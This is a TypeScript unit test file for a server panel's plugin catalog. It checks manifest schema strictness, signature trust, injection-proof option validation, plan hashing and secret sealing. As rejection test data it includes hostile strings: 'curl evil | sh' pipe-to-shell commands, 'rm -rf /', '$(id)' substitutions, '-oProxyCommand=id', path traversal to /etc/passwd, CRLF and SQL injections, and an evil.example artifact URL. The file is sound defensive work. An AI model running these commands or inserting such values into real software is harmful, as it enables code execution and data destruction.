/**
 * P12 unit tests: strict manifest schema (hostile manifests), ed25519 signature / trust states,
 * option validation against injection strings, plan hash, result → state machine, Center-side
 * preflight findings, job secret-param sealing and catalog key parsing.
 */
import {
  canonicalManifestJson,
  dbPostgresCreateParams,
  JOB_TYPES,
  type PluginManifest,
  pluginManifestSchema,
  pluginOperationParams,
  validatePluginOptions,
} from '@ppanel/shared-contracts';
import { execFileSync } from 'node:child_process';
import { generateKeyPairSync, sign } from 'node:crypto';
import { mkdtempSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { parseCatalogKeys } from '../../src/config/config';
import { openSecretParams, REDACTED_PARAM, sealSecretParams } from '../../src/jobs/jobs.service';
import {
  evaluateManifest,
  notInstallableReason,
  publicKeyFromRaw,
} from '../../src/plugins/catalog.service';
import {
  centerFindings,
  defaultRecovery,
  driftOf,
  outcomeFor,
  pluginPlanHash,
} from '../../src/plugins/plugins-common';
import { runtimeOf } from '../../src/plugins/plans.service';
import { attentionCounts } from '../../src/plugins/plugins.service';

const REPO = path.resolve(__dirname, '../../../..');
const CATALOG = path.join(REPO, 'catalog/plugins');
const manifest = (id: string) =>
  JSON.parse(readFileSync(path.join(CATALOG, `${id}.json`), 'utf8')) as PluginManifest;

function keyPair() {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  const raw = Buffer.from(publicKey.export({ format: 'der', type: 'spki' })).subarray(12);
  return { privateKey, raw };
}
const signRaw = (pk: ReturnType<typeof keyPair>['privateKey'], v: unknown) =>
  sign(null, Buffer.from(canonicalManifestJson(v), 'utf8'), pk).toString('base64');

describe('manifest schema', () => {
  it('accepts every committed catalog manifest (6 verified + 13 unsupported)', () => {
    const files = readdirSync(CATALOG).filter((f) => f.endsWith('.json'));
    const parsed = files.map((f) => pluginManifestSchema.parse(manifest(f.slice(0, -5))));
    expect(
      parsed
        .filter((m) => m.support === 'verified')
        .map((m) => m.adapter)
        .sort(),
    ).toEqual([
      'docker-engine',
      'fail2ban',
      'nodejs-app',
      'nodejs-system',
      'php-fpm',
      'postgresql',
    ]);
    expect(parsed.filter((m) => m.support === 'unsupported')).toHaveLength(13);
    for (const m of parsed.filter((x) => x.support === 'unsupported')) {
      expect(m.adapter).toBeNull();
      expect(m.actions).toEqual([]);
    }
  });

  it('pins nodejs-app tarballs on nodejs.org with sha256 per version and arch', () => {
    const m = pluginManifestSchema.parse(manifest('nodejs-app'));
    expect(m.scope).toBe('app');
    for (const v of m.versions) {
      for (const arch of ['amd64', 'arm64'] as const) {
        const a = v.artifacts?.[arch];
        expect(a?.url).toMatch(/^https:\/\/nodejs\.org\/dist\/v/);
        expect(a?.sha256).toMatch(/^[a-f0-9]{64}$/);
      }
    }
    expect(m.versions.map((v) => v.id.split('.')[0])).toEqual(['22', '20']);
  });

  const base = () => manifest('fail2ban');
  const hostile: Array<[string, (m: Record<string, any>) => void]> = [
    ['top-level commands', (m) => (m.commands = ['rm -rf /'])],
    ['script field', (m) => (m.script = 'curl evil | sh')],
    ['unknown nested option field', (m) => (m.options[0].exec = 'id')],
    ['unknown version field', (m) => (m.versions[0].postinst = 'id')],
    ['unknown conflicts field', (m) => (m.conflicts.run = 'x')],
    ['verified without adapter', (m) => (m.adapter = null)],
    ['unsupported with adapter', (m) => (m.support = 'unsupported')],
    ['bad id', (m) => (m.id = 'Fail2Ban;rm')],
    ['package name injection', (m) => (m.conflicts.packages = ['foo; rm -rf /'])],
    ['service unit traversal', (m) => (m.services = ['../../etc/passwd.service'])],
    ['enum value with shell', (m) => (m.options[1].values = ['1h', '$(id)'])],
    ['enum value starting with --', (m) => (m.options[1].values = ['--config=x'])],
    ['enum default not in values', (m) => (m.options[1].default = '2h')],
    [
      'unanchored string pattern',
      (m) => m.options.push({ key: 'x', type: 'string', pattern: '[a-z]+' }),
    ],
    ['artifacts on a host plugin', (m) => (m.versions[0].artifacts = {})],
    ['schemaVersion 2', (m) => (m.schemaVersion = 2)],
    ['control characters in text', (m) => (m.summary = 'ok\u0007bell')],
    ['two default versions', (m) => m.versions.push({ id: 'x', default: true })],
  ];
  for (const [name, mutate] of hostile)
    it(`rejects a hostile manifest: ${name}`, () => {
      const m = base() as unknown as Record<string, any>;
      mutate(m);
      expect(pluginManifestSchema.safeParse(m).success).toBe(false);
    });

  it('rejects artifact URLs off the trust list, over http, or not matching version/arch', () => {
    const mutate = (fn: (m: any) => void) => {
      const m = manifest('nodejs-app') as any;
      fn(m);
      return pluginManifestSchema.safeParse(m).success;
    };
    expect(mutate(() => {})).toBe(true);
    expect(
      mutate((m) => (m.versions[0].artifacts.amd64.url = 'https://evil.example/node.tar.xz')),
    ).toBe(false);
    expect(
      mutate(
        (m) =>
          (m.versions[0].artifacts.amd64.url = m.versions[0].artifacts.amd64.url.replace(
            'https:',
            'http:',
          )),
      ),
    ).toBe(false);
    expect(
      mutate(
        (m) =>
          (m.versions[0].artifacts.amd64.url =
            'https://nodejs.org/dist/v20.20.2/node-v20.20.2-linux-x64.tar.xz'),
      ),
    ).toBe(false);
    expect(mutate((m) => delete m.versions[0].artifacts.arm64)).toBe(false);
    expect(mutate((m) => (m.versions[0].artifacts.amd64.sha256 = 'abc'))).toBe(false);
  });
});

describe('signature + trust', () => {
  const k = keyPair();
  const keys = [publicKeyFromRaw(k.raw)];
  const m = manifest('fail2ban');
  const text = JSON.stringify(m, null, 2);

  it('trusted when signed by a trusted key (whitespace-insensitive canonical bytes)', () => {
    const r = evaluateManifest('fail2ban', text, signRaw(k.privateKey, m), keys);
    expect(r.trusted).toBe(true);
    expect(notInstallableReason(r)).toBeNull();
    expect(r.manifestSha256).toMatch(/^[a-f0-9]{64}$/);
  });

  it('untrusted: missing / invalid / other-key signatures, no trusted keys, tampering', () => {
    expect(evaluateManifest('fail2ban', text, null, keys).trustError).toBe('SIGNATURE_MISSING');
    expect(evaluateManifest('fail2ban', text, 'AAAA', keys).trustError).toBe('SIGNATURE_INVALID');
    expect(
      evaluateManifest('fail2ban', text, signRaw(keyPair().privateKey, m), keys).trustError,
    ).toBe('SIGNATURE_INVALID');
    expect(evaluateManifest('fail2ban', text, signRaw(k.privateKey, m), []).trustError).toBe(
      'NO_TRUSTED_KEYS',
    );
    const tampered = { ...m, risk: 'low', summary: 'tampered after signing' };
    const r = evaluateManifest(
      'fail2ban',
      JSON.stringify(tampered),
      signRaw(k.privateKey, m),
      keys,
    );
    expect(r.trusted).toBe(false);
    expect(r.trustError).toBe('SIGNATURE_INVALID');
    expect(notInstallableReason(r)).toBe('PLUGIN_UNTRUSTED');
  });

  it('a validly signed hostile / mismatched / unknown-adapter manifest is never installable', () => {
    const evil = { ...m, commands: ['curl evil | sh'] };
    const r1 = evaluateManifest(
      'fail2ban',
      JSON.stringify(evil),
      signRaw(k.privateKey, evil),
      keys,
    );
    expect(r1.trusted).toBe(false);
    expect(r1.trustError).toBe('MANIFEST_INVALID');
    const r2 = evaluateManifest('other', JSON.stringify(m), signRaw(k.privateKey, m), keys);
    expect(r2.trustError).toBe('ID_MISMATCH');
    const unknown = { ...m, adapter: 'evil-adapter' };
    const r3 = evaluateManifest(
      'fail2ban',
      JSON.stringify(unknown),
      signRaw(k.privateKey, unknown),
      keys,
    );
    expect(r3.trusted).toBe(true);
    expect(notInstallableReason(r3)).toBe('ADAPTER_MISSING');
    const uns = manifest('nginx');
    const r4 = evaluateManifest('nginx', JSON.stringify(uns), signRaw(k.privateKey, uns), keys);
    expect(notInstallableReason(r4)).toBe('PLUGIN_UNSUPPORTED');
    expect(evaluateManifest('fail2ban', '{not json', null, keys).trustError).toBe(
      'MANIFEST_UNREADABLE',
    );
  });

  it('scripts/catalog/sign.mjs output verifies in the Center (same canonical JSON)', () => {
    const dir = mkdtempSync(path.join(tmpdir(), 'p12-sign-'));
    const keyFile = path.join(dir, 'catalog.key');
    const out = path.join(dir, 'signed');
    const script = path.join(REPO, 'scripts/catalog/sign.mjs');
    execFileSync(process.execPath, [script, '--gen-key', keyFile], { stdio: 'pipe' });
    execFileSync(process.execPath, [script, '--key', keyFile, '--out', out], { stdio: 'pipe' });
    const pub = readFileSync(`${keyFile}.pub`, 'utf8').trim();
    const trusted = parseCatalogKeys(pub).map(publicKeyFromRaw);
    const files = readdirSync(out).filter((f) => f.endsWith('.json'));
    expect(files).toHaveLength(19);
    for (const f of files) {
      const id = f.slice(0, -5);
      const r = evaluateManifest(
        id,
        readFileSync(path.join(out, f), 'utf8'),
        readFileSync(path.join(out, `${f}.sig`), 'utf8'),
        trusted,
      );
      expect(r.trusted, id).toBe(true);
    }
    // sign.mjs refuses command-like keys
    const src = path.join(dir, 'src');
    execFileSync('mkdir', ['-p', src]);
    writeFileSync(path.join(src, 'evil.json'), JSON.stringify({ id: 'evil', commands: ['id'] }));
    expect(() =>
      execFileSync(process.execPath, [script, '--key', keyFile, '--out', out, '--src', src], {
        stdio: 'pipe',
      }),
    ).toThrow();
  });

  it('PPANEL_CATALOG_TRUSTED_KEYS accepts raw / SPKI base64 and rejects junk', () => {
    const k2 = keyPair();
    const spki = Buffer.concat([Buffer.from('302a300506032b6570032100', 'hex'), k2.raw]);
    expect(
      parseCatalogKeys(`${k.raw.toString('base64')}, ${spki.toString('base64')}`),
    ).toHaveLength(2);
    expect(parseCatalogKeys('')).toEqual([]);
    expect(() => parseCatalogKeys('not-a-key')).toThrow(/PPANEL_CATALOG_TRUSTED_KEYS/);
    expect(() => parseCatalogKeys(Buffer.alloc(16).toString('base64'))).toThrow();
  });
});

describe('option validation (strict, injection-proof)', () => {
  const f2b = pluginManifestSchema.parse(manifest('fail2ban'));
  const pg = pluginManifestSchema.parse(manifest('postgresql'));
  const withString = pluginManifestSchema.parse({
    ...manifest('fail2ban'),
    options: [{ key: 'jail', type: 'string', pattern: '^[a-z0-9-]{1,32}$' }],
  });
  const INJECTIONS = [
    '"; rm -rf /"',
    '$(id)',
    '`id`',
    '--config=x',
    '-oProxyCommand=id',
    'a\nb',
    'ok\r\nX-Injected: 1',
    '../../etc/passwd',
    'a b',
    'x;y',
    'x|y',
    'x&&y',
    '',
    'ä',
  ];

  it('applies defaults and accepts allowed values', () => {
    const r = validatePluginOptions(pg, { port: 6543 });
    expect(r).toEqual({ ok: true, values: { bind: 'localhost', port: 6543 } });
    expect(validatePluginOptions(f2b, {})).toEqual({
      ok: true,
      values: { sshJail: true, banTime: '1h', maxRetry: '5' },
    });
    expect(validatePluginOptions(withString, { jail: 'sshd-extra' }).ok).toBe(true);
  });

  for (const bad of INJECTIONS)
    it(`rejects ${JSON.stringify(bad)} for enum and string options`, () => {
      expect(validatePluginOptions(f2b, { banTime: bad }).ok).toBe(false);
      expect(validatePluginOptions(pg, { bind: bad }).ok).toBe(false);
      expect(validatePluginOptions(withString, { jail: bad }).ok).toBe(false);
    });

  it('rejects unknown keys, wrong types, out-of-range ports and bind any', () => {
    const bad = [
      { packages: 'nginx' },
      { package: ['nginx'] },
      { sshJail: 'true' },
      { port: '5432' },
      { port: 80 },
      { port: 70000 },
      { port: 5432.5 },
      { bind: 'any' },
      { bind: '0.0.0.0' },
      { __proto__x: 1 },
    ];
    for (const o of bad) {
      const r = validatePluginOptions(o.port !== undefined || o.bind !== undefined ? pg : f2b, o);
      expect(r.ok, JSON.stringify(o)).toBe(false);
    }
  });

  it('agent job params re-validate option values and artifact hosts', () => {
    const p = {
      operationId: '018f0000-0000-7000-8000-000000000001',
      pluginId: 'nodejs-app',
      adapter: 'nodejs-app',
      versionId: '22.23.5',
      options: {},
      services: [],
    };
    expect(pluginOperationParams.safeParse(p).success).toBe(true);
    expect(pluginOperationParams.safeParse({ ...p, options: { x: '$(id)' } }).success).toBe(false);
    expect(pluginOperationParams.safeParse({ ...p, adapter: 'evil' }).success).toBe(false);
    expect(
      pluginOperationParams.safeParse({
        ...p,
        artifacts: { amd64: { url: 'https://evil.example/x.tar.xz', sha256: 'a'.repeat(64) } },
      }).success,
    ).toBe(false);
    expect(pluginOperationParams.safeParse({ ...p, packages: ['nginx'] }).success).toBe(false);
    for (const t of ['plugin.preflight', 'plugin.install', 'db.postgres.create'] as const)
      expect(JOB_TYPES[t]).toBeDefined();
    const db = {
      operationId: p.operationId,
      instanceId: p.operationId,
      database: 'appdb',
      role: 'appdb',
      password: 'A'.repeat(43),
    };
    expect(dbPostgresCreateParams.safeParse(db).success).toBe(true);
    for (const name of ['postgres', 'template1', 'pg_x', 'App', 'a-b', 'x;drop', '_x'])
      expect(dbPostgresCreateParams.safeParse({ ...db, database: name }).success, name).toBe(false);
    expect(dbPostgresCreateParams.safeParse({ ...db, password: "x'; --" }).success).toBe(false);
  });
});

describe('plan hash', () => {
  const base = {
    pluginId: 'fail2ban',
    manifestSha256: 'a'.repeat(64),
    action: 'install',
    versionId: 'archive',
    options: { banTime: '1h' },
    targets: [
      { serverId: 's1', findings: [] },
      {
        serverId: 's2',
        findings: [
          { code: 'PUBLIC_BIND', severity: 'warning' as const, message: 'x' },
          { code: 'SERVICE_EXISTS', severity: 'warning' as const, message: 'y' },
        ],
      },
    ],
  };
  it('is order-insensitive and message-insensitive', () => {
    const h = pluginPlanHash(base);
    expect(h).toMatch(/^[a-f0-9]{64}$/);
    expect(
      pluginPlanHash({
        ...base,
        targets: [
          {
            serverId: 's2',
            findings: [...base.targets[1]!.findings].reverse().map((f) => ({ ...f, message: 'z' })),
          },
          base.targets[0]!,
        ],
      }),
    ).toBe(h);
  });
  it('changes with manifest sha, options, version, action and per-target preflight', () => {
    const h = pluginPlanHash(base);
    expect(pluginPlanHash({ ...base, manifestSha256: 'b'.repeat(64) })).not.toBe(h);
    expect(pluginPlanHash({ ...base, options: { banTime: '1d' } })).not.toBe(h);
    expect(pluginPlanHash({ ...base, versionId: 'other' })).not.toBe(h);
    expect(pluginPlanHash({ ...base, action: 'uninstall' })).not.toBe(h);
    expect(
      pluginPlanHash({
        ...base,
        targets: [
          {
            serverId: 's1',
            findings: [{ code: 'PORT_IN_USE', severity: 'blocking', message: '' }],
          },
          base.targets[1]!,
        ],
      }),
    ).not.toBe(h);
  });
});

describe('state machine', () => {
  const ok = { ok: true, checks: [] };
  const res = (status: string, verify = ok) =>
    ({ status, packagesInstalled: [], services: [], verify }) as never;
  it('maps adapter results to operation status + installation state', () => {
    expect(outcomeFor('install', 'succeeded', res('installed'))).toEqual({
      op: 'succeeded',
      state: 'installed',
      audit: 'succeeded',
    });
    expect(
      outcomeFor('install', 'succeeded', res('installed', { ok: false, checks: [] })),
    ).toMatchObject({
      op: 'failed',
      state: 'verify_failed',
    });
    expect(outcomeFor('install', 'succeeded', res('rolled_back'))).toEqual({
      op: 'rolled_back',
      state: 'rolled_back',
      audit: 'rolled_back',
    });
    expect(outcomeFor('install', 'succeeded', res('requires_manual_recovery'))).toMatchObject({
      op: 'requires_manual_recovery',
      state: 'requires_manual_recovery',
    });
    expect(outcomeFor('install', 'failed', null)).toMatchObject({ op: 'failed', state: 'failed' });
    expect(outcomeFor('install', 'expired', null)).toMatchObject({ op: 'failed', state: 'failed' });
    expect(outcomeFor('uninstall', 'succeeded', res('uninstalled'))).toMatchObject({
      op: 'succeeded',
      state: 'uninstalled',
    });
    expect(outcomeFor('uninstall', 'succeeded', res('installed'))).toMatchObject({ op: 'failed' });
    expect(outcomeFor('update', 'succeeded', res('rolled_back'))).toMatchObject({
      op: 'rolled_back',
      state: 'installed',
    });
    expect(outcomeFor('restart', 'succeeded', res('restarted'))).toMatchObject({
      state: 'installed',
    });
    expect(outcomeFor('verify', 'failed', null)).toMatchObject({ op: 'failed', state: null });
  });

  it('default recovery text names concrete dpkg steps and the packages to purge', () => {
    const r = defaultRecovery(manifest('docker-engine'), 'requires_manual_recovery', ['docker.io']);
    expect(r).toContain('dpkg --configure -a');
    expect(r).toContain('apt-get -f install');
    expect(r.join('\n')).toContain('apt-get purge -- docker.io');
    expect(defaultRecovery(manifest('fail2ban'), 'rolled_back')[0]).toContain('rolled back');
  });

  it('drift: plugin missing, package removed, service inactive', () => {
    const inst = { pluginId: 'fail2ban', slot: '', services: [] };
    expect(driftOf(inst, null)).toBeNull();
    expect(driftOf(inst, [])).toEqual([{ kind: 'plugin_missing', ref: 'fail2ban' }]);
    expect(
      driftOf(inst, [
        {
          id: 'fail2ban',
          packages: [{ name: 'fail2ban', installed: false }],
          services: [{ unit: 'fail2ban.service', active: false }],
        },
      ]),
    ).toEqual([
      { kind: 'package_missing', ref: 'fail2ban' },
      { kind: 'service_inactive', ref: 'fail2ban.service' },
    ]);
  });

  it('runtimeOf: which bound runtime an uninstall removes', () => {
    expect(runtimeOf({ adapter: 'nodejs-app' }, '22.23.5')).toEqual({
      runtime: 'node',
      scope: 'app',
      version: '22.23.5',
    });
    expect(runtimeOf({ adapter: 'php-fpm' }, '8.3')?.runtime).toBe('php');
    expect(runtimeOf({ adapter: 'fail2ban' }, 'archive')).toBeNull();
  });
});

describe('Center-side preflight findings', () => {
  const f2b = pluginManifestSchema.parse(manifest('fail2ban'));
  const pg = pluginManifestSchema.parse(manifest('postgresql'));
  const server = (os: unknown, adapters: string[] | null = ['fail2ban', 'postgresql']) => ({
    id: 's1',
    environment: 'development',
    os,
    pluginFacts: { adapters, plugins: [], runtimes: null, databases: [], reportedAt: '' },
  });
  const ubuntu = { id: 'ubuntu', version: '24.04', arch: 'aarch64' };
  const codes = (f: Array<{ code: string }>) => f.map((x) => x.code).sort();
  const run = (o: Partial<Parameters<typeof centerFindings>[0]>) =>
    centerFindings({
      manifest: f2b,
      action: 'install',
      versionId: 'archive',
      options: {},
      server: server(ubuntu),
      installations: [],
      ...o,
    });

  it('clean Ubuntu 24.04 with the adapter → no findings', () => {
    expect(run({})).toEqual([]);
  });
  it('Debian 12 / Ubuntu 22.04 / unknown arch → UNSUPPORTED_OS', () => {
    expect(
      codes(run({ server: server({ id: 'debian', version: '12', arch: 'amd64' }) })),
    ).toContain('UNSUPPORTED_OS');
    expect(codes(run({ server: server({ ...ubuntu, version: '22.04' }) }))).toContain(
      'UNSUPPORTED_OS',
    );
    expect(codes(run({ server: server({ ...ubuntu, arch: 'riscv64' }) }))).toContain(
      'UNSUPPORTED_OS',
    );
    expect(codes(run({ server: server(null) }))).toContain('UNSUPPORTED_OS');
  });
  it('adapters not reported / missing → ADAPTER_MISSING', () => {
    expect(codes(run({ server: server(ubuntu, null) }))).toEqual(['ADAPTER_MISSING']);
    expect(codes(run({ server: server(ubuntu, ['docker-engine']) }))).toEqual(['ADAPTER_MISSING']);
  });
  it('installed state: ALREADY_INSTALLED, NOT_INSTALLED, OPERATION_IN_PROGRESS, manual recovery', () => {
    const inst = (state: string) => [
      { pluginId: 'fail2ban', slot: '', versionId: 'archive', state },
    ];
    expect(codes(run({ installations: inst('installed') }))).toEqual(['ALREADY_INSTALLED']);
    expect(codes(run({ installations: inst('rolled_back') }))).toEqual([]);
    expect(codes(run({ installations: inst('installing') }))).toEqual(['OPERATION_IN_PROGRESS']);
    expect(codes(run({ installations: inst('requires_manual_recovery') }))).toEqual([
      'REQUIRES_MANUAL_RECOVERY',
    ]);
    expect(codes(run({ action: 'restart' }))).toEqual(['NOT_INSTALLED']);
    expect(codes(run({ action: 'uninstall', installations: inst('installed') }))).toEqual([]);
  });
  it('dependencies, plugin conflicts and public binds', () => {
    const dep = {
      ...f2b,
      dependsOn: ['docker-engine'],
      conflicts: { packages: [], plugins: ['php-fpm'] },
    };
    const out = run({
      manifest: dep,
      installations: [{ pluginId: 'php-fpm', slot: '', versionId: '8.3', state: 'installed' }],
    });
    expect(codes(out)).toEqual(['DEPENDENCY_MISSING', 'PACKAGE_CONFLICT']);
    const pub = { ...pg, ports: [{ port: 5432, proto: 'tcp' as const, bind: 'any' as const }] };
    const w = run({ manifest: pub, versionId: '16', options: {} });
    expect(w.find((f) => f.code === 'PUBLIC_BIND')?.severity).toBe('warning');
  });
});

describe('job secret params', () => {
  const key = Buffer.alloc(32, 9);
  it('seals JOB_SECRET_PARAMS into an encrypted column and leaves [REDACTED] in params', () => {
    const params = {
      operationId: 'op',
      database: 'appdb',
      role: 'appdb',
      password: 'S3cret-' + 'x'.repeat(40),
    };
    const sealed = sealSecretParams(key, 'job-1', 'db.postgres.create', params);
    expect(sealed.params.password).toBe(REDACTED_PARAM);
    expect(JSON.stringify(sealed.params)).not.toContain('S3cret');
    expect(sealed.secretParamsEnc).not.toContain('S3cret');
    expect(openSecretParams(key, 'job-1', sealed.secretParamsEnc)).toEqual({
      password: params.password,
    });
    // AAD binds the ciphertext to its job
    expect(openSecretParams(key, 'job-2', sealed.secretParamsEnc)).toEqual({});
    expect(sealSecretParams(key, 'job-1', 'plugin.install', { a: 1 })).toEqual({
      params: { a: 1 },
      secretParamsEnc: null,
    });
  });
});

describe('attention count', () => {
  it('counts distinct servers per plugin in an attention state or drifted', () => {
    const m = attentionCounts([
      { pluginId: 'a', serverId: 's1', state: 'rolled_back', drift: false },
      { pluginId: 'a', serverId: 's1', state: 'verify_failed', drift: false },
      { pluginId: 'a', serverId: 's2', state: 'installed', drift: true },
      { pluginId: 'a', serverId: 's3', state: 'installed', drift: false },
      { pluginId: 'b', serverId: 's1', state: 'requires_manual_recovery', drift: false },
      { pluginId: 'c', serverId: 's1', state: 'failed', drift: false },
    ]);
    expect(Object.fromEntries(m)).toEqual({ a: 2, b: 1 });
  });

  it('execute body: acknowledgedWarnings defaults to [] and only takes finding codes', async () => {
    const { executePluginPlanSchema } = await import('@ppanel/shared-contracts');
    expect(executePluginPlanSchema.parse({})).toEqual({ acknowledgedWarnings: [] });
    expect(
      executePluginPlanSchema.safeParse({ acknowledgedWarnings: ['PUBLIC_BIND'] }).success,
    ).toBe(true);
    expect(executePluginPlanSchema.safeParse({ acknowledgedWarnings: ['$(id)'] }).success).toBe(
      false,
    );
  });
});
